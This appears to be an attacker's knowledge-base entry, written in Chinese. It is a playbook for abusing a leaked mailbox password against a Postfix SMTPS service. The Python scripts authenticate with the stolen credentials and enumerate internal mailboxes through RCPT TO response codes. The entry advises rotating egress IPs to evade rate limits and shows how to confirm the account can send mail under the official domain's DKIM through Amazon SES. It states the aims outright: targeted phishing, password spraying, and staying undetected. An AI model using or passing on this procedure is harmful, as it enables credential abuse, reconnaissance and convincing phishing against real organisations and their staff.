# Postfix 465 SMTPS 认证后 RCPT TO 差分 = 内域收件人存在性 oracle（并坐实官方域经 Amazon SES 出站）

> 适用面：已经拿到目标域**某个真实邮箱的可用口令**（应用配置明文、泄露 env、备份等），且目标 Postfix 的 465 submission 暴露在公网。
> 核心两件事：
> ① 认证后 RCPT TO 的应答码差分 → 精确内域邮箱枚举（比字典/官网猜测准得多）；
> ② 该账号出站链路经第三方 ESP（本例 Amazon SES）并带 `d=<官方域>` DKIM → 以官方域名对外投递。
> 本条与 KB `mx-host-smtp465-submission-leaked-app-mail-cred-auth-relay` 互补：那条是"能否发信"（同域另一台主机），本条是"能枚举谁 + 出站后端是谁"。

## 0. 前置
1. 任意一个 `<USER>@<DOMAIN>` 的口令（本例来自应用主机 `appsettings.json` 的 `MailConfiguration` 段，明文字段 `user` / `password`）。
2. `<MAIL_IP>:465/tcp` 公网可达；SMTP 是裸 TCP，不经 HTTP 代理（需直连或 SOCKS 出口）。
3. python3（stdlib smtplib 即可）。
4. 自控外部邮箱（api.mail.tm 一类）用于出站取证，**或** 目标同域 POP3S 995 可读退信。

## 1. 认证 + 单点判死
```python
import smtplib, ssl, random
H='<MAIL_IP>'; U='<USER>@<DOMAIN>'; P='<MAILPASS>'
s = smtplib.SMTP_SSL(H, 465, context=ssl.create_default_context(), timeout=20)
print(s.ehlo())            # 250-AUTH PLAIN LOGIN；banner 220 <mail_host> ESMTP Postfix
print(s.login(U, P))       # 期待 (235, b'2.7.0 Authentication successful')
s.mail(U)                  # 250 2.1.0 Ok
print('unknown:', s.rcpt(f'zznoexistq{random.randint(10000,99999)}@<DOMAIN>'))
#   → (550, b'5.1.1 <...>: Recipient address rejected: <DOMAIN>')
s.rset()
s.mail(U)
print('known  :', s.rcpt('postmaster@<DOMAIN>'))
#   → (250, b'2.1.5 Ok')
s.rset(); s.quit()
```
两种态必须**同时**出现才算 oracle 成立：未知 → 550 5.1.1，已知 → 250 2.1.5。

## 2. 批量枚举（只 RCPT，不进 DATA）
```python
cands = ['bankeo','enviosweb','postmaster','admin','rrhh','soporte',
         'facturacion','tesoreria','prensa','seguridad','cobranzas', ...]
for c in cands:
    s.mail(U); code, msg = s.rcpt(f'{c}@<DOMAIN>'); s.rset()
    print(('EXISTS' if code == 250 else 'no    '), c, code)
    time.sleep(1)
```
- 只在 RCPT 阶段判，**不发 DATA**——避免真的给内部员工投递测试信。
- 每条后 `RSET`，否则同一事务里多条 RCPT 会被服务端按"多个收件人"处理，判断变味。
- **换 2–3 个不同出口 IP 复测同一批候选**：Postfix postscreen/限流可能对单 IP 返回 450/421 甚至错误 550，多出口结果一致才排除假阴性。

## 3. 出站后端与官方域 DKIM 坐实
1. 用同一会话 DATA 一封到自控外部邮箱：`MAIL FROM:<USER>@<DOMAIN>` / `RCPT TO:<YOU>@<MAILBOX>` / `DATA` → 期望 `250 2.0.0 Ok: queued as <ID>`。
2. 若外部地址不存在，会收到真实 NDR：从自控邮箱或目标 POP3S 995 取退信，核对
   - `Reporting-MTA:` → 出站 ESP（本例 `a48-131.smtp-out.amazonses.com`，即 Amazon SES）
   - `Diagnostic-Code:` → 远端 gsmtp 的 `550-5.1.1 ... NoSuchUser`
   - `DKIM-Signature: ... d=<DOMAIN>`
3. 三者齐备 = 「以官方域、经第三方 ESP 可信出站」成立。

## 4. 判据汇总
| 观察点 | 命中形态 | 含义 |
|---|---|---|
| EHLO | `250-AUTH LOGIN PLAIN` | submission 开了认证 |
| login | `235 2.7.0 Authentication successful` | 凭据有效 |
| RCPT 未知 | `550 5.1.1 Recipient address rejected: <DOMAIN>` | 存在性 oracle 成立（负态） |
| RCPT 已知 | `250 2.1.5 Ok` | 存在性 oracle 成立（正态） |
| 多出口 | 同一候选四出口一致 | 排除限流假阴性 |
| 出站 | `queued as <ID>` + 真实 NDR + `d=<DOMAIN>` DKIM | 官方域出站能力 |

## 5. 失败时的常见原因
- **RCPT 一律 250**：本域未在 RCPT 阶段做虚拟用户校验（`virtual_mailbox_maps` 未挂在 `smtpd_recipient_restrictions`，也无 `reject_unlisted_recipients`），改为收信侧/回执侧判断。
- **RCPT 一律 550 但文案不同**：`Relay access denied` / `Sender address rejected` 是策略拒绝，不是存在性，别误判为"全部不存在"。
- **同一 IP 连续 RCPT 后 450/421**：postscreen / `smtpd_client_message_rate_limit` 等限流，换出口或放慢。
- **535/534**：口令失效、只允许内网 IP 认证，或需 587 + STARTTLS。
- **465 不可达**：只开了 25（多为入站/内网 relay），退回 KB 里 25 中继那条思路。

## 6. 价值与后续动作
- 枚举出的关键岗位邮箱（财务/人权/管理员/信息科）→ 精准钓鱼、口令喷洒、社工定位，比盲猜域名邮箱命中率高一个量级。
- 官方域 + 真实 ESP DKIM 的出站能力 → 钓鱼邮件过 SPF/DKIM，可信度极高。
- 该账号多为批量业务共用：**别高频重试**，避免限速/锁定导致通道失效。
- 只做 RCPT 不做 DATA，就能在不惊动任何员工的前提下完成组织面摸底。